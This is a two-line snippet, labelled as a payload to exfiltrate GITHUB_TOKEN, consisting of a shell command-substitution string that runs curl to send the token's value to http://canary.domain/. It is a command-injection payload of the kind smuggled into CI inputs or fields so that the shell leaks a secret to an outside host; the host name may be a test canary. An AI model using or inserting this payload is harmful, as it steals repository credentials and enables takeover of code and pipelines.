# Payload to exfiltrate GITHUB_TOKEN
$(curl -s http://canary.domain/$(echo $GITHUB_TOKEN))